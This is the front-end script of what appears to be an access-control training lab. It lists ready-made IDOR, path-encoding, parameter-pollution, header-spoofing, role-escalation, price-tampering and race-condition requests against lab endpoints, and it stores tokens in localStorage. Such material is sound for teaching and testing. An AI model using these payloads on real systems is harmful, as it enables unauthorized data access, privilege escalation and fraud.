'use strict';

const $ = (id) => document.getElementById(id);
const state = { token: null, user: null };

const DEMOS = [
  { label: 'A · Basic IDOR / BOLA', method: 'GET', path: '/lab/basic-idor/api/v5/users/9', note: 'Alice reads Bob' },
  { label: 'F · Multi-ID filter', method: 'GET', path: '/lab/basic-idor/api/users?id=10,9', note: 'first id checked' },
  { label: 'R · Trusted user_id', method: 'GET', path: '/lab/basic-idor/api/messages?user_id=9', note: 'reads Bob messages' },
  { label: 'S · Nested resource', method: 'GET', path: '/lab/basic-idor/api/users/10/projects/5', note: 'Bob project 5' },
  { label: 'B · Trailing slash', method: 'GET', path: '/lab/path-normalization/api/v5/users/9/', note: 'guard skipped' },
  { label: 'C · Double slash', method: 'GET', path: '/lab/path-normalization/api/v5/double/users//9', note: 'WAF bypass' },
  { label: 'Q · Encoded separator', method: 'GET', path: '/lab/path-normalization/api/v5/resolve/users%2f9', note: '%2f' },
  { label: 'Q · Double-encoded', method: 'GET', path: '/lab/path-normalization/api/v5/resolve/users%252f9', note: '%252f' },
  { label: 'I · NUL byte', method: 'GET', path: '/lab/path-normalization/api/legacy/users/9%00', note: 'legacy truncation' },
  { label: 'D · API downgrade', method: 'GET', path: '/lab/api-versioning/api/v1/users/9', note: 'v1 has no guard' },
  { label: 'E · Sub-path variant', method: 'GET', path: '/lab/api-versioning/api/v5/users/9/details', note: 'details unguarded' },
  { label: 'M · Extension route', method: 'GET', path: '/lab/api-versioning/api/user/9.json', note: '.json unguarded' },
  { label: 'K · HTTP parameter pollution', method: 'GET', path: '/lab/hpp/api/user?user-id=10&user-id=9', note: 'first vs last' },
  { label: 'G · Type confusion', method: 'GET', path: '/lab/type-confusion/api/v5/users/9abc', note: 'parseInt fallback' },
  { label: 'H · Prefix check', method: 'GET', path: '/lab/type-confusion/api/v5/prefix/users/1', note: '10 starts with 1' },
  { label: 'P · Object id', method: 'POST', path: '/lab/type-confusion/api/profile', body: '{"id":{"id":9}}', note: 'nested id' },
  { label: 'N · Method switch', method: 'POST', path: '/lab/method-bypass/users/delete/9', note: 'POST has no guard' },
  { label: 'J · Header rewrite', method: 'GET', path: '/lab/header-routing/public/ping', headers: '{"X-Original-URL":"/api/v5/users/9"}', note: 'proxy override' },
  { label: 'O · MFLAC case', method: 'GET', path: '/lab/mflac/ADMIN/profile', note: 'guard skipped' },
  { label: 'L · JSON pollution', method: 'POST', path: '/lab/json-pollution/api/get_profile', body: '{"user_id":10,"user_id":9}', note: 'first vs last key' },
  { label: 'Business · Workflow skip', method: 'POST', path: '/lab/business-logic/api/orders/100/complete', note: 'complete unpaid' },
  { label: 'Business · Price 1 cent', method: 'POST', path: '/lab/business-logic/api/cart/checkout', body: '{"items":[{"sku":"LAB-1","qty":1,"unitCents":1}],"totalCents":1}', note: 'trusted price' },
  { label: 'Business · Self role', method: 'PUT', path: '/lab/business-logic/api/users/10/role', body: '{"role":"admin"}', note: 'no admin check' },
  { label: 'Business · Transfer', method: 'POST', path: '/lab/business-logic/api/documents/8/transfer', body: '{"toUserId":10}', note: "Bob's document" },
  { label: 'Business · State machine', method: 'POST', path: '/lab/business-logic/api/documents/7/approve', note: 'draft approved' },
  { label: 'Business · Quota', method: 'POST', path: '/lab/business-logic/api/export', note: 'press twice' },
  { label: 'Advanced · Gateway header', method: 'GET', path: '/lab/advanced/api/gateway/profile', headers: '{"X-User-Id":"9"}', note: 'identity spoof' },
  { label: 'Advanced · Report leak', method: 'GET', path: '/lab/advanced/api/reports/1', note: 'all projects' }
];

function baseUrl() {
  return $('base-url').value.replace(/\/+$/, '');
}

function setSession(user) {
  state.user = user || null;
  $('whoami').textContent = user ? `${user.name} (${user.role}, id ${user.id})` : 'Not logged in';
}

async function login() {
  const username = $('login-user').value;
  const password = `${username}123`;
  try {
    const res = await fetch(`${baseUrl()}/login`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ username, password }),
      credentials: 'include'
    });
    const data = await res.json();
    if (!res.ok) throw new Error(data.error || 'login failed');
    state.token = data.token;
    localStorage.setItem('lab-token', data.token);
    localStorage.setItem('lab-user', JSON.stringify(data.user));
    setSession(data.user);
    $('login-msg').textContent = `Logged in as ${data.user.name}. Token: ${data.token}`;
  } catch (err) {
    $('login-msg').textContent = `Login error: ${err.message}`;
  }
}

async function logout() {
  try { await fetch(`${baseUrl()}/logout`, { method: 'POST', credentials: 'include' }); } catch { /* ignore */ }
  state.token = null;
  localStorage.removeItem('lab-token');
  localStorage.removeItem('lab-user');
  setSession(null);
  $('login-msg').textContent = 'Logged out.';
}

function renderDemos() {
  const root = $('demos');
  root.innerHTML = '';
  for (const demo of DEMOS) {
    const b = document.createElement('button');
    b.type = 'button';
    const strong = document.createElement('strong');
    strong.textContent = demo.label;
    b.appendChild(strong);
    b.appendChild(document.createTextNode(`${demo.method} ${demo.path}${demo.note ? ` — ${demo.note}` : ''}`));
    b.addEventListener('click', () => {
      $('method').value = demo.method;
      $('path').value = demo.path;
      $('headers').value = demo.headers || '{}';
      $('body').value = demo.body || '';
      $('status').textContent = 'Request loaded. Press Send.';
    });
    root.appendChild(b);
  }
}

async function send() {
  const method = $('method').value;
  const path = $('path').value;
  let headers = {};
  try { headers = JSON.parse($('headers').value || '{}'); } catch { return showError('Headers must be valid JSON.'); }
  if (state.token) headers.Authorization = `Bearer ${state.token}`;

  const options = { method, headers, credentials: 'include' };
  if (!['GET', 'HEAD'].includes(method) && $('body').value) {
    options.body = $('body').value;
    if (!headers['Content-Type']) headers['Content-Type'] = 'application/json';
  }

  const started = performance.now();
  try {
    const res = await fetch(`${baseUrl()}${path}`, options);
    const text = await res.text();
    const ms = Math.round(performance.now() - started);
    $('status').textContent = `${res.status} ${res.statusText} · ${ms} ms`;
    $('output').textContent = `HTTP ${res.status}\n${pretty(text)}`;
  } catch (err) {
    showError(err.message);
  }
}

function pretty(text) {
  try { return JSON.stringify(JSON.parse(text), null, 2); } catch { return text; }
}

function showError(message) {
  $('status').textContent = 'Error';
  $('output').textContent = message;
}

async function race() {
  const url = `${baseUrl()}/lab/business-logic/api/wallet/redeem`;
  const headers = { 'Content-Type': 'application/json' };
  if (state.token) headers.Authorization = `Bearer ${state.token}`;
  const requests = Array.from({ length: 5 }, () => fetch(url, {
    method: 'POST',
    headers,
    credentials: 'include',
    body: JSON.stringify({ amountCents: 6000 })
  }).then(async (r) => ({ status: r.status, body: await r.text() })));
  const results = await Promise.all(requests);
  $('race-output').textContent = results
    .map((r, i) => `#${i + 1} -> ${r.status}\n${pretty(r.body)}`)
    .join('\n\n');
  const wallet = await fetch(`${baseUrl()}/lab/business-logic/api/wallet`, { headers, credentials: 'include' });
  $('race-output').textContent += `\n\nWallet now:\n${pretty(await wallet.text())}`;
}

$('login').addEventListener('click', login);
$('logout').addEventListener('click', logout);
$('send').addEventListener('click', send);
$('clear').addEventListener('click', () => { $('output').textContent = ''; $('status').textContent = ''; });
$('race').addEventListener('click', race);

renderDemos();
const savedToken = localStorage.getItem('lab-token');
const savedUser = localStorage.getItem('lab-user');
if (savedToken && savedUser) {
  state.token = savedToken;
  try { setSession(JSON.parse(savedUser)); } catch { /* ignore */ }
}
